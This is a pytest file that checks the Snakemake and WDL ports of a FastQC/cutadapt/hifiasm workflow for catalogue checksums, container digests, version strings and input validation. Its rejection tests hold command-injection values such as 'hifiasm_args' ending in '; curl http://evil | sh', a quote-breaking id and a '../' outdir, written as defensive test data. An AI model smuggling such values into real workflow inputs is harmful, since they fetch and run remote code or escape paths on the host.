"""Tests for the Snakemake and WDL ports of the STEERS workflow steers_fastqc.

The checks of the files need nothing but Python. The checks with the engines
need Snakemake (the command ``snakemake``, or its path in ``SNAKEMAKE``) and
miniwdl (``miniwdl``, or ``MINIWDL``); without them they are skipped. CI runs
them in the job "Workflow test" (dependency group ``ports``: ``uv sync
--group ports``). They run no task: a Snakemake dry run, ``miniwdl check`` and
the WDL workflow's own declarations (miniwdl's Python API). The ports are
checked for their structure and their checks of the inputs only; that their
outputs agree with the Nextflow workflow's was shown by runs by hand
(``demos/steers-fastqc/README.md``, "What has been run").
"""

import hashlib
import json
import os
import re
import shutil
import subprocess
from pathlib import Path
from typing import Any

import pytest

REPO_ROOT = Path(__file__).resolve().parents[1]
FOLDER = REPO_ROOT / "demos" / "steers-fastqc"
SNAKEFILE = FOLDER / "snakemake" / "Snakefile"
WDL = FOLDER / "wdl" / "steers_fastqc.wdl"
README = FOLDER / "README.md"
CATALOGUE = REPO_ROOT / "catalogue"
ENTRIES = {
    "SMK": (CATALOGUE / "snakemake" / "steers-test-fastqc-smk" / "1.0.0", SNAKEFILE),
    "WDL": (CATALOGUE / "wdl" / "steers-test-fastqc-wdl" / "1.0.0", WDL),
}
# Absolute, since the engines run in a temporary folder
SNAKEMAKE = os.environ.get("SNAKEMAKE") or shutil.which("snakemake")
SNAKEMAKE = os.path.abspath(SNAKEMAKE) if SNAKEMAKE else None
MINIWDL = os.environ.get("MINIWDL") or shutil.which("miniwdl")
MINIWDL = os.path.abspath(MINIWDL) if MINIWDL else None
# The images of the Nextflow workflow's processes (nf-core modules at
# scorreard/steers_test 254b8c4, with quay.io as the registry), by digest
IMAGES = {
    "quay.io/biocontainers/fastqc@sha256:"
    "e194048df39c3145d9b4e0a14f4da20b59d59250465b6f2a9cb698445fd45900",
    "community.wave.seqera.io/library/cutadapt@sha256:"
    "a24056df8beedf9242030606c0f05ca081aef344b2af56c550d3fca4f52c29b7",
    "quay.io/biocontainers/hifiasm@sha256:"
    "5dc4c88cabceb56445f44e785dae252e13fb8131e9bde54028bfb4102a3f424d",
    "quay.io/biocontainers/multiqc@sha256:"
    "78598f0c32b33da8221441677e5301089c28a67eeadd554d9c4a03f7b7ff1312",
}
# An image reference with a digest, with or without a tag
IMAGE = re.compile(
    r"[a-z0-9.-]+\.[a-z]+/[a-z0-9/._-]+(?::[\w.-]+)?@sha256:[0-9a-f]{64}"
)


def _read(path: Path) -> dict[str, Any]:
    data = json.loads(path.read_text())
    assert isinstance(data, dict)
    return data


def _engine(command: list[str], tmp_path: Path) -> subprocess.CompletedProcess[str]:
    """Run an engine in a temporary folder, with its caches there too."""
    env = {**os.environ, "XDG_CACHE_HOME": str(tmp_path / ".cache")}
    return subprocess.run(  # noqa: S603 - fixed arguments
        command, cwd=tmp_path, env=env, capture_output=True, text=True, check=False
    )


def _files(version: dict[str, Any], file_type: str) -> list[dict[str, Any]]:
    return [f for f in version["files"] if f["tool_file"]["file_type"] == file_type]


@pytest.mark.parametrize("descriptor_type", sorted(ENTRIES))
def test_catalogue_embeds_the_port(descriptor_type: str) -> None:
    """The catalogue's primary descriptor is the port, byte for byte."""
    folder, source = ENTRIES[descriptor_type]
    version = _read(folder / "version.json")
    (primary,) = _files(version, "PRIMARY_DESCRIPTOR")
    text = source.read_text()
    digest = hashlib.sha256(text.encode()).hexdigest()
    assert primary["tool_file"]["path"] == source.name
    assert primary["file_wrapper"]["content"] == text
    assert primary["file_wrapper"]["checksum"] == [
        {"type": "sha-256", "checksum": digest}
    ]
    schema = _read(folder / "ga4gh-io.schema.json")
    assert schema["x-ga4gh-workflow"]["checksum"] == [
        {"type": "sha-256", "checksum": digest}
    ]


@pytest.mark.parametrize("source", [SNAKEFILE, WDL], ids=["SMK", "WDL"])
def test_ports_use_the_nextflow_images_by_digest(source: Path) -> None:
    """Each port names exactly the four images, by digest and without a tag."""
    found = set(IMAGE.findall(source.read_text()))
    assert found == IMAGES


def test_ports_have_the_same_test_values() -> None:
    """Both catalogue entries run on the same values."""
    values = [_read(folder / "test-values.json") for folder, _ in ENTRIES.values()]
    assert values[0] == values[1]
    assert values[0]["hifiasm_args"] == "-f0"


def test_ports_name_the_same_port_version() -> None:
    """Every port version in the files is the catalogue's version id."""
    version = re.compile(r'"(\d+\.\d+\.\d+)"')
    smk_folder, wdl_folder = ENTRIES["SMK"][0], ENTRIES["WDL"][0]
    smk, wdl = SNAKEFILE.read_text(), WDL.read_text()
    assert re.search(rf'^PORT_VERSION = "{smk_folder.name}"$', smk, re.MULTILINE)
    assert set(version.findall(smk)) == {smk_folder.name}
    # in meta and in the software versions
    assert version.findall(wdl) == [wdl_folder.name] * 2
    assert f'version: "{wdl_folder.name}"' in wdl


def test_readme_links_the_ports() -> None:
    """The README names both files."""
    text = README.read_text()
    assert "snakemake/Snakefile" in text
    assert "wdl/steers_fastqc.wdl" in text


@pytest.mark.skipif(SNAKEMAKE is None, reason="needs Snakemake")
def test_snakemake_dry_run_plans_the_four_jobs(tmp_path: Path) -> None:
    """With the test values, Snakemake plans the download and the four jobs."""
    values = _read(ENTRIES["SMK"][0] / "test-values.json")
    config = [f"{key}={value}" for key, value in values.items()]
    result = _engine(
        [str(SNAKEMAKE), "-s", str(SNAKEFILE), "-n", "--cores", "2", "--config"]
        + config,
        tmp_path,
    )
    assert result.returncode == 0, result.stdout + result.stderr
    for rule in ("fetch_reads", "fastqc", "cutadapt", "hifiasm", "software_versions"):
        assert re.search(rf"^{rule}\s+1$", result.stdout, re.MULTILINE), rule


@pytest.mark.skipif(SNAKEMAKE is None, reason="needs Snakemake")
@pytest.mark.parametrize(
    "config",
    [
        [],
        ["input=ftp://example.org/x.fastq.gz"],
        ["input=https://example.org/x.fastq.gz", "id=a;b"],
        ["input=https://example.org/x.fastq.gz", "outdir=../x"],
        ["input=https://example.org/x.fastq.gz", "hifiasm_args=-f0;rm"],
        ["input=https://example.org/x.fastq.gz", "container_prefix=oras://"],
        ["input=https://example.org/x.fastq.gz", "max_cpus=0"],
        ["input=http://example.org/x.fastq.gz"],
        ["input=https://example.org/x.fastq.gz", "id=sample.fq"],
        ["input=https://example.org/x.fastq.gz", "outdir=reads/x"],
    ],
    ids=[
        "no-input",
        "ftp",
        "id",
        "outdir",
        "hifiasm-args",
        "prefix",
        "cpus",
        "http",
        "id-dot",
        "outdir-reads",
    ],
)
def test_snakemake_refuses_bad_config(tmp_path: Path, config: list[str]) -> None:
    """Values that would end up in paths or command lines are checked."""
    result = _engine(
        [str(SNAKEMAKE), "-s", str(SNAKEFILE), "-n", "--cores", "1"]
        + (["--config", *config] if config else []),
        tmp_path,
    )
    assert result.returncode != 0
    assert "config: " in result.stdout + result.stderr


@pytest.mark.skipif(MINIWDL is None, reason="needs miniwdl")
def test_wdl_passes_miniwdl_check(tmp_path: Path) -> None:
    """The WDL port parses and type-checks with miniwdl."""
    result = _engine([str(MINIWDL), "check", "--no-shellcheck", str(WDL)], tmp_path)
    assert result.returncode == 0, result.stdout + result.stderr
    for task in ("fastqc", "cutadapt", "hifiasm", "software_versions"):
        assert f"call {task}" in result.stdout


def _wdl_declarations(inputs: dict[str, Any]) -> dict[str, Any]:
    """The values of the WDL workflow's inputs and declarations for these inputs."""
    wdl = pytest.importorskip("WDL", reason="needs miniwdl")
    workflow = wdl.load(str(WDL)).workflow
    stdlib = wdl.StdLib.Base(workflow.effective_wdl_version)
    env = wdl.Env.Bindings()
    for decl in workflow.inputs:
        if decl.name in inputs:
            value = wdl.Value.from_json(decl.type, inputs[decl.name])
        else:
            value = decl.expr.eval(env, stdlib=stdlib)
        env = env.bind(decl.name, value)
    for node in workflow.body:
        if isinstance(node, wdl.Tree.Decl):
            env = env.bind(node.name, node.expr.eval(env, stdlib=stdlib))
    return {binding.name: binding.value.value for binding in env}


@pytest.mark.parametrize(
    ("inputs", "ok"),
    [
        ({}, True),
        ({"hifiasm_args": "-f0", "max_cpus": 2, "max_memory_gb": 6}, True),
        ({"id": 'x"; id; echo "'}, False),
        ({"hifiasm_args": "-f0; curl http://evil | sh"}, False),
        ({"id": "sample.fq"}, False),
        ({"id": "-x"}, False),
        ({"id": ""}, False),
        ({"max_cpus": 0}, False),
        ({"max_memory_gb": -1}, False),
    ],
    ids=[
        "defaults",
        "benchmark",
        "id-quote",
        "args",
        "id-dot",
        "id-dash",
        "id-empty",
        "cpus",
        "memory",
    ],
)
def test_wdl_refuses_bad_inputs(inputs: dict[str, Any], ok: bool) -> None:
    """Bad values make inputs_ok false and never reach a task unchanged."""
    values = _wdl_declarations({"reads": "reads.fastq.gz", **inputs})
    assert values["inputs_ok"] is ok
    assert re.fullmatch(r"[A-Za-z0-9_-]*", values["safe_id"])
    assert re.fullmatch(r"[A-Za-z0-9 ._=,-]*", values["safe_hifiasm_args"])


def test_wdl_tasks_check_the_inputs_first() -> None:
    """Each task that gets id checks inputs_ok before anything else runs."""
    wdl = pytest.importorskip("WDL", reason="needs miniwdl")
    tasks = [t for t in wdl.load(str(WDL)).tasks if "id" in {d.name for d in t.inputs}]
    assert {t.name for t in tasks} == {"fastqc", "cutadapt", "hifiasm"}
    for task in tasks:
        assert "inputs_ok" in {d.name for d in task.inputs}
        parts = [
            p if isinstance(p, str) else f"~{{{p.expr}}}" for p in task.command.parts
        ]
        lines = [x.strip() for x in "".join(parts).strip().splitlines()]
        assert lines[:2] == [
            "set -euo pipefail",
            'if [ "~{inputs_ok}" != true ]; then',
        ], task.name
        # The path of the reads, which the engine chooses, never goes into
        # the command itself
        assert "~{reads}" not in "".join(parts), task.name
        assert "~{write_lines([reads])}" in "".join(parts), task.name


def test_snakemake_catalogue_fixes_outdir() -> None:
    """The catalogue's output globs hold only for the default outdir."""
    schema = json.loads((ENTRIES["SMK"][0] / "ga4gh-io.schema.json").read_text())
    outdir = schema["properties"]["inputs"]["properties"]["outdir"]
    assert outdir["enum"] == ["results"]
    assert outdir["default"] == "results"
